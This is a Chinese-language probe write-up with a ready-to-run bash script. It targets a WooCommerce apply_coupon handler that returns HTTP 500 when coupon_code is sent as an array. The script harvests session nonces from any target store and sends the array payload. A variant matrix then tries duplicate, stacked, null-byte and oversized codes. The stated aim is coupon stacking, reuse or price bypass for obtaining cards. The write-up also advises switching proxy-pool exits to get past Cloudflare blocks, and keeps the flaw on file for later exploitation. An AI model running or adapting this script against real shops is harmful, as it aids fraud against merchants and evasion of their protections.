# WooCommerce ?wc-ajax=apply_coupon 数组入参 → 500（错误处理缺陷，非获卡面）

## 定性
- 真实缺陷：WooCommerce 官方 wc-ajax `apply_coupon` handler 缺类型守卫。站点已全局禁用优惠券后，handler 仍按标量假设读 `coupon_code`（`sanitize_text_field(wp_unslash($_POST['coupon_code']))`），传数组后下游 TypeError 未被捕获 → PHP 致命错误 → WP 输出 184B critical error 页 + HTTP 500。
- 业务影响为零：优惠券在站点级关闭（Store API 回 `woocommerce_rest_cart_coupon_disabled`），500 分支不产生折扣、不写券、不改 cart。**不能用于获卡**。
- 复用价值：作为「优惠券叠加 / 重复使用 / 绕价」这条路的止损判据。先打这条确认 coupons 是否 disabled，再决定要不要继续投入。
- 500 页未泄露路径/堆栈/版本号（生产模式 display_errors 关闭），无信息泄露增量。

## 前置
- 匿名会话即可（无需账号）。
- 需同会话的 `apply_coupon_nonce`：先 GET `/cart/`，从页内 `wc_cart_params` 提取。
- 出口必须能拿到站点 200 窗口（直连被 CF 403 时需换代理池出口）。

## 复现脚本
```bash
#!/usr/bin/env bash
# WooCommerce ?wc-ajax=apply_coupon 数组入参 → 500（错误处理缺陷）
# 用法：T=https://<target> bash woocommerce_apply_coupon_array_500.sh
set -u
T="${T:-https://<target>}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
JAR=cj_wc.txt
CURL=(curl -sk -m 30 -A "$UA")

# ---- 0) 出口可用性（必须先做，排除 CF 假阴性）----
"${CURL[@]}" "$T/" -o /dev/null -w '[gate] %{http_code} %{size_download}\n'
# 期望 200 + 大页面（>100KB）。403 «Attention Required» ⇒ 换出口重来

# ---- 1) 取 apply_coupon_nonce（同会话）----
"${CURL[@]}" -c "$JAR" -b "$JAR" "$T/cart/" -o cart.html
NONCE=$(grep -oE '"apply_coupon_nonce":"[0-9a-f]+"' cart.html | head -1 | cut -d'"' -f4)
echo "apply_coupon_nonce=$NONCE"

# ---- 2) 主判据：数组入参 → 500（跑 3 轮）----
for i in 1 2 3; do
  "${CURL[@]}" -c "$JAR" -b "$JAR" -X POST "$T/?wc-ajax=apply_coupon" \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    --data "coupon_code[]=AAA&coupon_code[]=BBB&security=$NONCE" \
    -o "r500_$i.b" -w "[array#$i] %{http_code} %{size_download}\n"
  sleep 2
done
head -c 300 r500_1.b; echo
# 命中：500 / 184B / <p>There has been a critical error on this website.</p>

# ---- 3) 标量对照：同会话同 nonce → 200/0B（3 轮交错）----
for i in 1 2 3; do
  "${CURL[@]}" -c "$JAR" -b "$JAR" -X POST "$T/?wc-ajax=apply_coupon" \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    --data "coupon_code=AAA&security=$NONCE" \
    -o /dev/null -w "[scalar#$i] %{http_code} %{size_download}\n"
  sleep 2
done

# ---- 4) 阴性对照（证明 500 专属该 handler，不是任意 POST）----
"${CURL[@]}" -c "$JAR" -b "$JAR" -X POST "$T/?wc-ajax=zzz_nonexistent_action" \
  --data 'x=1' -o /dev/null -w '[bad-action] %{http_code} %{size_download}\n'      # 200/0B
"${CURL[@]}" -c "$JAR" -b "$JAR" -X POST "$T/?wc-ajax=apply_coupon" \
  --data "coupon_code=&security=$NONCE" -o r_empty.b -w '[empty] %{http_code} %{size_download}\n'
cat r_empty.b; echo                                                               # 200/98B 业务文案
"${CURL[@]}" -c "$JAR" -b "$JAR" -X POST "$T/?wc-ajax=get_refreshed_fragments" \
  -o /dev/null -w '[fragments] %{http_code} %{size_download}\n'                    # 200/真 JSON

# ---- 5) 业务上限：Store API 确认优惠券被站点级禁用 ----
CNONCE=$(curl -sk -m 30 -A "$UA" -b "$JAR" -c "$JAR" \
  "$T/?rest_route=/wc/store/v1/cart" -D - -o /dev/null \
  | grep -i '^Nonce:' | tr -d '\r' | awk '{print $2}')
curl -sk -m 30 -A "$UA" -b "$JAR" -c "$JAR" -X POST \
  "$T/?rest_route=/wc/store/v1/batch" -H 'Content-Type: application/json' \
  -d "{\"requests\":[{\"method\":\"POST\",\"path\":\"/wc/store/v1/cart/apply-coupon\",\"body\":{\"code\":\"ZZZNONEXIST47124\"},\"headers\":{\"Nonce\":\"$CNONCE\"}}]}"
echo
# 判读：207 + woocommerce_rest_cart_coupon_disabled / "Coupons are disabled." ⇒ 无折扣面，止损

# ---- 6) 变体矩阵（每轮后独立复查 cart）----
for body in "coupon_code=AAA&coupon_code=AAA&coupon_code=AAA&security=$NONCE" \
            "coupon_code=AAA&coupon_code=BBB&coupon_code=CCC&coupon_code=DDD&security=$NONCE" \
            "coupon_code=aaa&security=$NONCE" \
            "coupon_code=%20AAA%20&security=$NONCE" \
            "coupon_code=AAA%00&security=$NONCE" \
            "coupon_code=$(printf 'A%.0s' $(seq 1 512))&security=$NONCE" ; do
  "${CURL[@]}" -c "$JAR" -b "$JAR" -X POST "$T/?wc-ajax=apply_coupon" \
    -H 'Content-Type: application/x-www-form-urlencoded' --data "$body" \
    -o /dev/null -w '[variant] %{http_code} %{size_download}\n'
  "${CURL[@]}" -c "$JAR" -b "$JAR" "$T/?rest_route=/wc/store/v1/cart" \
    -o cart_after.json -w '[cart] %{http_code} %{size_download}\n'
done
# 判据：coupons 恒 []、totals.total_discount 恒 0、totals.total_price 与 items_count 不变
```

## 判据速查
| 现象 | 含义 |
|---|---|
| 500 / 184B WP critical error + 标量 200 / 0B | 缺陷坐实（数组入参专属） |
| 500 体含 `__CF$cv$params` / "Attention Required" | Cloudflare 合成页，不是 WP 错误，结论不成立 |
| Store API 回 `woocommerce_rest_cart_coupon_disabled` | 优惠券站点级关闭 → 零折扣面，立即止损 |
| 200 / 98B 「Please enter a coupon code.」 | nonce 对但 code 为空，属正常业务分支 |
| 200 / 0B 且 cart 无变化 | 数组请求被吞（补丁已加类型守卫），本条不适用 |

## 失败常见原因
- **不带同一 Cookie jar**：nonce 与购物车不在同一会话 → 回业务文案或 0B，看不到 500。
- **用 `/wp-json/` 而不是 `?rest_route=`**：CF 520 的站点上 /wp-json/ 不可达，拿不到 cart/Nonce。
- **直连出口被 CF 403**：全部阴性，需换出口后重跑；先把 gate 那一步跑绿。
- **只看状态码不看 body**：CF 的 500 与 WP 的 500 形态不同，必须核对 184B critical error 页。
- **把「500 出现」直接当成可利用**：必须再打 Store API 与 cart 复查，确认有无折扣/券落库。

## 后续升级条件
若站点日后重新启用优惠券，同一类型守卫缺失可能升级为可利用点（数组形态进入 `WC_Cart::apply_coupon()` 后的其它分支）。留档待复测。